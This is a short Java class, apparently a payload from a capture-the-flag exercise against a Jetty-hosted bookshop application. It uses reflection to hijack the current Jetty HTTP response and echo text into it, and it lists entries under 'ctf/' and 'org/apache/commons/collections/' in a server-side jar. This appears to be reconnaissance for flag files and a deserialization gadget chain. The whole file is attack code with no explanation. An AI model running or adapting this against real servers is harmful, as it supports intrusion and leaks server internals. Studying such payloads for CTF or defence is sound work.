import java.util.zip.*;
import java.nio.file.*;

public class ZipList {
  static final String PATH = "/opt/bookshop/random.jar";
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    try (ZipFile z = new ZipFile(PATH)) {
      z.stream().filter(e -> e.getName().startsWith("ctf/") || e.getName().startsWith("org/apache/commons/collections/")).forEach(e -> sb.append(e.getName()).append("\n"));
    }
    echo(sb.toString());
  }
}
